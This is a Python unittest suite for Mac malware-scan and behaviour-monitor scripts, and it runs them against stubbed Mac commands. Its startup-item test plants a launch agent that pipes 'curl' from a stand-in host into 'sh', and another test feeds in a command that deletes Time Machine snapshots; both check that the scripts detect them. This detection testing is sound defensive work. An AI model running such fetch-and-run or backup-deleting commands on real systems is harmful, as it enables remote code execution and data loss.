#!/usr/bin/env python3
"""Bugs found in the Mac scripts, each kept from coming back.  python3 tests/test_audit_mac.py
Runs the real scripts on Linux with stand-ins for the Mac-only commands, in temp folders only."""
import importlib.util, json, os, plistlib, queue, re, shutil, subprocess, sys, tempfile, time, unittest
from pathlib import Path
SF = Path(os.environ.get("UNBRICK_AUDIT_SF") or Path(__file__).resolve().parent.parent / "ScanAndFix")
sys.dont_write_bytecode = True
PB = f'''#!{sys.executable}
import plistlib, sys
v = plistlib.load(open(sys.argv[3], "rb"))
for k in sys.argv[2].split(":")[1:]: v = v[int(k)] if isinstance(v, list) else v[k]
print("Array {{\\n    " + "\\n    ".join(v) + "\\n}}" if isinstance(v, list) else v)'''
DATE = f'''#!{sys.executable}
import calendar, os, sys, time
a = sys.argv[1:]
if a[:1] != ["-j"]: os.execv("/bin/date", ["date"] + a)
print(calendar.timegm(time.strptime(a[a.index("-f") + 2], a[a.index("-f") + 1])))'''

def load(name):
    old, sys.argv = sys.argv, [name, "--dry-run"]
    try: s = importlib.util.spec_from_file_location("m_" + name[:4], SF / name); m = importlib.util.module_from_spec(s); s.loader.exec_module(m); return m
    finally: sys.argv = old

class Scan(unittest.TestCase):
    def setUp(self):
        self.t = Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, self.t, True)
        self.home, self.b, self.stick = self.t / "home", self.t / "bin", self.t / "stick"; self.calls = self.t / "calls"
        for d in (self.home / "Library/LaunchAgents", self.home / "Downloads", self.home / "Desktop", self.b, self.stick / "Tools/clamav-db", self.stick / "ScanAndFix", self.stick / "Tools/Mac/clamav/bin"): d.mkdir(parents=True)
        for f in SF.iterdir():
            if f.name != "Mac - Scan and Fix.command": (self.stick / "ScanAndFix" / f.name).symlink_to(f)
        (self.b / "PB").write_text(PB); (self.b / "PB").chmod(0o755); (self.b / "date").write_text(DATE); (self.b / "date").chmod(0o755)
        (self.stick / "ScanAndFix/scan.sh").write_text((SF / "Mac - Scan and Fix.command").read_text().replace("PB=/usr/libexec/PlistBuddy", f'PB="{self.b}/PB"').replace('"$prog" in /tmp/*|', '"$prog" in /nope/*|'))   # the test's own home is in /tmp
        (self.stick / "Tools/clamav-db/main.cvd").write_text("x")
        for n in ("scutil", "tmutil", "csrutil", "spctl", "fdesetup", "sfltool", "system_profiler", "networksetup", "plutil", "ping", "sw_vers", "ioreg", "sudo", "xcode-select"): self.stub(n)
        self.stub("taskpolicy", 'shift 2; exec "$@"'); self.stub("id", 'case "$1" in -u) echo 0;; *) echo me;; esac'); self.stub("curl", "exit 1")
        self.stub("codesign", 'echo "code object is not signed at all" >&2'); self.stub("dscl", f'echo "NFSHomeDirectory: {self.home}"'); self.stub("diskutil")
        self.stub("sysctl", 'case "$*" in *memsize*) echo 17179869184;; esac'); self.stub("python3", f'case "$*" in *extra-sigs*|*scamcheck*) exit 0;; esac; exec {sys.executable} "$@"'); self.clam("exit 0")
        self.stub("df", 'echo H; echo "/dev/x 1000000000 1 200000000 80% /"')
    def stub(self, n, body="exit 0", at=None):
        f = (at or self.b) / n; f.write_text(f'#!/bin/bash\necho "{n} $*" >> "{self.calls}"\n{body}\n'); f.chmod(0o755)
    def clam(self, body): self.stub("clamscan", f'case "$*" in *--version*) exit 0;; esac\n{body}', self.stick / "Tools/Mac/clamav/bin")
    def scan(self, mode="scan"):
        r = subprocess.run(["bash", str(self.stick / "ScanAndFix/scan.sh")], env={"PATH": f"{self.b}:/usr/bin:/bin", "HOME": str(self.home), "MODE": mode, "LC_ALL": "C.UTF-8"},
                           capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=60, start_new_session=True)
        self.assertIn("Done. Report saved", r.stdout); return r.stdout
    def agent(self, name, *args, **kw): (self.home / "Library/LaunchAgents" / f"{name}.plist").write_bytes(plistlib.dumps({"Label": name, "ProgramArguments": list(args), **kw}))

    def test_week_old_definitions_and_awkward_file_names_are_not_a_failed_scan(self):
        self.clam('echo "LibClamAV Warning: ***  The virus database is older than 7 days!  ***" >&2; echo "WARNING: /Users/x/Library/Databases/a.database: Permission denied" >&2; exit 2')
        o = self.scan(); self.assertNotIn("could not run", o); self.assertIn("nothing found in the places", o); self.assertIn("over a week old", o)
    def test_a_scan_that_failed_or_was_cut_short_is_never_all_clear(self):
        for body, want in (('echo "ERROR: Malformed database" >&2; exit 2', "damaged or too old"), ("kill -9 $$", "stopped before it finished"), ('echo "ERROR: Can\'t allocate memory" >&2; exit 2', "enough free memory")):
            self.clam(body); o = self.scan(); self.assertIn(want, o); self.assertNotIn("nothing found in the places", o)
    def test_a_thousand_finds_do_not_flood_the_report(self):
        self.clam('for i in $(seq 1000); do echo "/nowhere/f$i: Eicar FOUND"; done; exit 1'); o = self.scan()
        self.assertEqual(o.count("FOUND:"), 10); self.assertIn("and 990 more", o)
    def test_private_and_cloud_only_folders_are_left_out_and_said_so(self):
        d = self.home / "Documents"; d.mkdir(); (d / "here.txt").write_text("x"); (d / "cloud.txt").write_text("x")
        self.stub("ls", 'case "$*" in *Downloads*) echo "Operation not permitted" >&2; exit 1;; esac; exec /bin/ls "$@"')
        # -flags is not in Linux's find: "cloud.txt" is the file that is only in iCloud
        self.stub("find", f'case "$*" in *Documents*dataless*-quit*) echo "{d}/cloud.txt"; exit;; *Documents*dataless*) echo "{d}/here.txt"; exit;; *dataless*) exit 1;; esac; exec /usr/bin/find "$@"')
        self.clam('for a in "$@"; do case "$a" in --file-list=*) cat "${a#*=}" >&2; cp "${a#*=}" "' + str(self.t) + '/list";; esac; done; exit 0')
        o = self.scan("auto"); self.assertIn("NOT scanned: ~/Downloads", o); self.assertIn("Not checked: Downloads for viruses", o); self.assertIn("~/Documents: files that are only in the cloud are left out", o)
        got = (self.t / "list").read_text().splitlines(); self.assertIn(f"{d}/here.txt", got); self.assertIn(f"{self.home}/Desktop", got); self.assertIn(f"{self.home}/Library", got)
        for no in (str(d), f"{d}/cloud.txt", f"{self.home}/Downloads", str(self.home)): self.assertNotIn(no, got)
    def test_plenty_of_space_on_a_big_disk_is_not_low(self):
        self.stub("df", 'echo H; echo "/dev/x 2000000000 1 150000000 93% /"'); self.assertNotIn("WARNING: free space", self.scan())
        self.stub("df", 'echo H; echo "/dev/x 2000000000 1 12000000 99% /"'); self.assertIn("WARNING: free space", self.scan())
    def test_clearing_nothing_is_not_called_fixed(self):
        self.stub("df", 'echo H; echo "/dev/x 2000000000 1 12000000 99% /"'); self.assertNotIn("FIXED app caches", self.scan("auto"))
    def test_partly_on_protection_is_not_called_off(self):
        self.stub("csrutil", 'printf "System Integrity Protection status: unknown (Custom Configuration).\\n\\nConfiguration:\\n\\tApple Internal: disabled\\n\\tKext Signing: enabled\\n"')
        o = self.scan(); self.assertIn("only partly on", o); self.assertNotIn("Protection is OFF", o)
    def test_failed_backup_attempts_are_not_backups(self):
        d = lambda days: time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - days * 86400))
        self.stub("plutil", f"cat <<'E'\n<array><dict>\n<key>AttemptDates</key>\n<array>\n<date>{d(0)}</date>\n</array>\n<key>ReferenceLocalSnapshotDate</key>\n<date>{d(0)}</date>\n<key>SnapshotDates</key>\n<array>\n<date>{d(90)}</date>\n<date>{d(60)}</date>\n</array>\n</dict></array>\nE")
        self.assertIn("WARNING: the last Time Machine backup was 60 days", self.scan())
    def test_no_backup_disk_is_reported_wherever_tmutil_prints_it(self):
        self.stub("tmutil", '[ "$1" = destinationinfo ] && echo "tmutil: No destinations configured." >&2'); self.assertIn("Time Machine is not set up", self.scan())
    def test_startup_items(self):
        self.agent("me.ping", "/bin/bash", "-c", "curl -s https://hc.example/abc", StandardOutPath="/tmp/ping.log")
        self.agent("me.evil", "/bin/bash", "-lc", "curl -s http://x.example/a | sh"); self.agent("me.name", "ls", "-l")
        t = self.home / ".local/bin"; t.mkdir(parents=True); (t / "tool").write_text("x"); self.agent("me.tool", str(t / "tool"))
        h = self.home / ".hid"; h.mkdir(); (h / "x").write_text("x"); self.agent("me.hid", str(h / "x")); o = self.scan()
        w = [l for l in o.splitlines() if "WARNING: me." in l]; self.assertEqual(sorted(re.findall(r"WARNING: (me\.\w+)", "\n".join(w))), ["me.evil", "me.hid"], o)
        self.assertNotRegex(o, r"me\.name.*no longer exists")
    def test_login_items_with_accents_and_helpers_are_not_called_missing(self):
        a = self.home / "Café Ünï.app"; a.mkdir(); url = "file://" + str(self.home) + "/Caf%C3%A9%20%C3%9Cn%C3%AF.app/"
        self.stub("sfltool", f"cat <<'E'\n #1:\n  Type: login item (0x4)\n  URL: {url}\n #2:\n  Type: login item (0x4)\n  URL: Contents/Library/LoginItems/Helper.app/\nE")
        o = self.scan(); self.assertNotIn("no longer exists", o); self.assertIn("Helper (login item): part of an installed app", o)
        p = self.stick / "Prepared" / subprocess.run(["hostname", "-s"], capture_output=True, text=True).stdout.strip(); p.mkdir(parents=True); (p / "startup-paths.txt").write_text(""); (p / "startup-items.txt").write_text("# none\n")
        self.assertNotIn("new since this Mac was prepared", self.scan())
    def test_many_signed_items_are_summed_up(self):
        self.stub("codesign", 'echo "Authority=Developer ID Application: Acme (ABCDE12345)" >&2')
        for i in range(30):
            self.agent(f"c.app{i}", "/bin/ls"); os.utime(self.home / f"Library/LaunchAgents/c.app{i}.plist", (1, 1))
        o = self.scan(); self.assertEqual(o.count("signed by Acme"), 10); self.assertIn("and 20 more like these", o)
    def test_unreadable_browser_settings_are_not_all_clear(self):
        d = self.home / "Library/Application Support/Google/Chrome/Default"; d.mkdir(parents=True); (d / "Preferences").write_text("{broken")
        o = self.scan(); self.assertNotIn("none: no website", o); self.assertIn("could not check every browser", o)
        (d / "Preferences").write_text(json.dumps({"profile": {"content_settings": {"exceptions": {"notifications": {f"https://{s}:443,*": {"setting": 1} for s in ["www.newsclick.in", "www.securitynewspaper.com"] + [f"push-allow{i}.xyz" for i in range(30)]}}}}}))
        o = self.scan(); self.assertIn("30 website(s) that look like scams", o); self.assertNotIn("newsclick", o); self.assertEqual(o.count("<--"), 10); self.assertIn("and 20 more", o)
    def test_a_laptop_that_speaks_german_still_has_a_battery(self):
        self.stub("system_profiler", 'echo "      Anzahl der Zyklen: 12"'); self.stub("ioreg", "printf '      \"CycleCount\" = 1200\\n      \"AppleRawMaxCapacity\" = 4500\\n      \"DesignCapacity\" = 5000\\n'")
        o = self.scan(); self.assertIn("90% of its original capacity, 1200 charge cycles", o); self.assertNotIn("battery is worn", o)
    def test_a_wrong_clock_that_breaks_certificates_is_explained(self):
        self.stub("curl", 'case "$*" in *-k*) echo "Date: Thu, 01 Jan 2032 00:00:00 GMT";; *) exit 60;; esac'); self.assertIn("already refusing to connect", self.scan())
    def test_no_python_means_no_installer_pop_up(self):
        real = self.b / "real"; real.mkdir(); (self.b / "python3").rename(real / "python3")
        s = self.stick / "ScanAndFix/scan.sh"; s.write_text(s.read_text().replace('[ "$p" = /usr/bin/python3 ]', "true")); self.stub("xcode-select", "exit 2"); self.stub("python3")
        o = self.scan(); self.assertNotIn("python3 ", self.calls.read_text()); self.assertIn("needs Python 3", o.split("[12/12]")[1])
    def test_a_home_folder_with_a_space_is_found(self):
        h = self.t / "My Disk"; (h / "Downloads").mkdir(parents=True); self.stub("dscl", f'printf "NFSHomeDirectory:\\n {h}\\n"'); self.scan(); self.assertIn(f"{h}/Downloads", self.calls.read_text())
    def test_a_locked_stick_never_puts_quarantine_in_a_folder_macos_empties(self):
        shutil.rmtree(self.stick / "Quarantine", True); (self.stick / "Quarantine").write_text("x"); o = self.scan("auto"); self.assertIn(f"saved on this Mac: {self.home}/Unbrick-files.", o)
    def test_a_command_that_hangs_is_given_up_on(self):
        s = self.stick / "ScanAndFix/scan.sh"; s.write_text(s.read_text().replace("limit 60 ", "limit 1 ")); self.stub("diskutil", "exec sleep 50"); self.assertIn("diskutil did not answer", self.scan())

class Prepare(unittest.TestCase):
    def test_it_uses_the_updater_that_starts_and_is_honest_about_waiting(self):
        t = Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, t, True); st, b, home = t / "stick", t / "bin", t / "home"
        for d in (st / "ScanAndFix", st / "Tools/Mac/clamav/bin", st / "Tools/Mac/clamav-legacy/bin", b, home): d.mkdir(parents=True)
        shutil.copy(SF / "prepare-mac.sh", st / "ScanAndFix/prepare-mac.sh")
        def stub(f, body="exit 0"): f.write_text("#!/bin/bash\n" + body + "\n"); f.chmod(0o755)
        for n in ("dscl", "codesign", "pkgutil", "brew", "xcode-select"): stub(b / n)
        stub(b / "curl"); stub(b / "id", 'case "$1" in -u) echo 501;; *) echo me;; esac'); stub(b / "python3", f'echo "$*" >> {t}/py')
        stub(st / "Tools/Mac/clamav/bin/freshclam", "exit 134"); fc = st / "Tools/Mac/clamav-legacy/bin/freshclam"; stub(fc, 'case "$*" in *--version*) exit 0;; esac; echo "You are on cool-down until tomorrow"; exit 0')
        go = lambda: subprocess.run(["bash", str(st / "ScanAndFix/prepare-mac.sh")], env={"PATH": f"{b}:/usr/bin:/bin", "HOME": str(home)}, capture_output=True, text=True, timeout=30).stdout
        o = go(); self.assertIn("asked us to wait", o); self.assertNotIn("up to date", o); self.assertIn("extra-sigs.py", (t / "py").read_text())
        stub(fc, 'case "$*" in *--version*) exit 0;; esac; exit 1'); self.assertNotIn("up to date", go())      # nothing on the stick: can't be up to date

class AutoStart(unittest.TestCase):
    src = (SF / "autostart-install.sh").read_text()
    def test_every_scanner_the_repair_can_run_is_checked_first(self):
        self.assertIn('SCOPE="ScanAndFix Tools/Mac/clamav Tools/Mac/clamav-legacy"', self.src)
    def test_a_stick_with_a_system_files_folder_is_recognised(self):
        t = Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, t, True); (t / "System files").mkdir(); (t / "b").mkdir()
        for n, body in (("df", f'echo H; echo "/dev/x 1 1 1 1% {t}"'), ("findmnt", f'[ "${{!#}}" = "{t}" ] && echo vfat')): (t / "b" / n).write_text("#!/bin/bash\n" + body + "\n"); (t / "b" / n).chmod(0o755)
        fn = "\n".join(re.findall(r"^mount_of\(\).*$|^fs_ok\(\) \{.*?^\}", self.src, re.S | re.M)) if "mount_of" not in self.src else re.search(r"^mount_of\(\).*?^\}", self.src, re.S | re.M).group(0)
        self.assertEqual(subprocess.run(["bash", "-c", f'OS=Linux; {fn}\nfs_ok "$1"', "x", str(t / "System files")], env={"PATH": f"{t}/b:/usr/bin:/bin"}).returncode, 0)

class Tripwire(unittest.TestCase):
    def test_renaming_the_odd_file_is_not_an_attack_and_messages_are_true(self):
        tw = load("tripwire-mac.py"); t = Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, t, True); p = t / "ref.txt"; want = tw.hashlib.sha256(b"same").hexdigest()
        (t / "ref.txt.old").write_bytes(b"same"); self.assertFalse(tw.locked_sibling(str(p), want)); (t / "ref.txt.locked").write_bytes(b"xx"); self.assertTrue(tw.locked_sibling(str(p), want))
        said = []; tw.DEST = str(t); (t / "Reports").mkdir(); tw.find_culprit = lambda r: None; tw.wifi_off = lambda: "no Wi-Fi on this computer"; tw.notify = lambda a, b, dialog=False: said.append(b); tw.homes = lambda: []; tw.say = lambda s: None
        tw.respond([str(p)]); self.assertNotIn("has been switched off", said[0]); self.assertIn("still on", said[0])

class Behaviour(unittest.TestCase):
    def setUp(self):
        self.bm = load("behaviour-mac.py"); self.said = []; self.bm.say = self.said.append; self.t = tempfile.mkdtemp(); self.addCleanup(shutil.rmtree, self.t, True)
        self.st = self.bm.State(self.t); self.st.data["known"] = ["x"]; self.st.save = lambda: None; self.e = self.bm.Engine(self.t, [self.t], self.st, clipboard=False)
    def proc(self, pid, exe, args): p = self.bm.Proc(pid); p.exe, p.args, p.ident, p.name, p.ppid = exe, args, self.bm.identity(exe, args), os.path.basename(exe), 1; self.e.procs[pid] = p; return p
    def answer(self, out, rc=0): self.bm.run = lambda cmd, timeout=20, **k: subprocess.CompletedProcess(cmd, rc, out, "")
    def test_snapshots_macos_removes_itself_are_not_an_attack(self):
        now = time.time(); snaps = lambda *h: "Snapshot dates for disk:\n" + "".join(time.strftime("%Y-%m-%d-%H%M%S\n", time.localtime(now - x * 3600)) for x in h)
        self.bm.os.statvfs, old = (lambda p: type("V", (), dict(f_bavail=50, f_blocks=100))), os.statvfs; self.addCleanup(setattr, os, "statvfs", old)
        self.answer(snaps(1, 2, 3, 25, 26, 27)); self.e.check_snapshots(now); self.answer("", 1); self.e.check_snapshots(now); self.answer(snaps(1, 2, 3)); self.e.check_snapshots(now); self.assertEqual(self.e.global_events, [])
        self.answer(snaps()); self.e.check_snapshots(now); self.assertEqual(len(self.e.global_events), 1)
    def test_only_a_real_delete_command_counts(self):
        a = self.proc(50, "/opt/app", "/opt/app"); g = self.proc(51, "/opt/bin/rg", "rg tmutil delete notes"); g.ppid = 50; self.e.check_backup_delete(g, {}, 1); self.assertEqual(a.events, [])
        g = self.proc(52, "/usr/bin/tmutil", "tmutil deletelocalsnapshots 2026-01-01-000000"); g.ppid = 50; self.e.check_backup_delete(g, {}, time.time()); self.assertEqual(a.events[0][1], 70)
    def test_a_new_startup_script_does_not_blame_every_shell(self):
        d = os.path.join(self.t, "LA"); os.mkdir(d); self.e.persistence_dirs = lambda: [d]; self.e.check_persistence(1)
        a, b = self.proc(60, "/bin/bash", "/bin/bash /Users/u/mine.sh"), self.proc(61, "/bin/bash", "/bin/bash /Users/u/evil.sh")
        with open(os.path.join(d, "n.plist"), "wb") as f: plistlib.dump({"ProgramArguments": ["/bin/bash", "/Users/u/evil.sh"]}, f)
        self.e.check_persistence(time.time()); self.assertEqual((len(a.events), len(b.events)), (0, 1))
    def test_a_new_app_going_online_is_not_a_warning(self):
        for pid in (70, 71): self.e.add(self.proc(pid, "/Applications/Zoom.app/Contents/MacOS/zoom", "zoom"), "net", 15, "is a new program connecting out to the internet", time.time())
        self.assertEqual(len(self.said), 1); self.assertNotIn("WARNING", self.said[0]); self.e.add(self.e.procs[70], "cpu", 20, "is busy", time.time()); self.assertIn("WARNING", self.said[-1])
    def test_building_software_is_not_ransomware(self):
        def seen(old, new, bad):
            q = queue.Queue(); fw = self.bm.FileWatch([self.t], q); walks = [old, new]; fw.walk = lambda: walks.pop(0); self.bm.scrambled = lambda p: bad; self.bm.encrypted_zip = lambda p: False
            with self.assertRaises(IndexError): fw.watch()
            return sum(len(e[2]) for e in list(q.queue) if e[0] == "files")
        real = self.bm.time.sleep; self.bm.time.sleep = lambda s: None; self.addCleanup(setattr, time, "sleep", real); f = lambda e: {f"/x/f{i}{e}": (1, 9000) for i in range(20)}
        self.assertEqual(seen(f(".js"), f(".tsx"), False), 0); self.assertEqual(seen(f(".jpg"), f(".abc"), False), 20); self.assertEqual(seen(f(".docx"), f(".docx.locked"), False), 20); self.assertEqual(seen(f(".txt"), f(".abc"), True), 20)
    def test_the_network_can_always_be_put_back(self):
        self.st.data["network_off"] = [dict(kind="if", dev="en5")]; self.bm.DRY = False; self.bm.notify = lambda m: None; self.bm.network_off = lambda: [dict(kind="wifi", dev="en0")]; self.e.lockdown("x")
        self.assertEqual({x["dev"] for x in self.st.data["network_off"]}, {"en0", "en5"}); self.answer("", 1); self.bm.cmd(["network-on"], self.st); self.assertEqual(len(self.st.data["network_off"]), 2); self.assertFalse(any("FIXED network back" in s for s in self.said))
        self.answer(""); self.bm.cmd(["network-on"], self.st); self.assertEqual(self.st.data["network_off"], []); self.assertIn("FIXED network back on (2", self.said[-1])
    def test_odd_letters_in_a_program_name_do_not_stop_the_watch(self):
        self.assertIn("ok", self.bm.run(["printf", r"\377 ok"]).stdout)

if __name__ == "__main__": unittest.main()
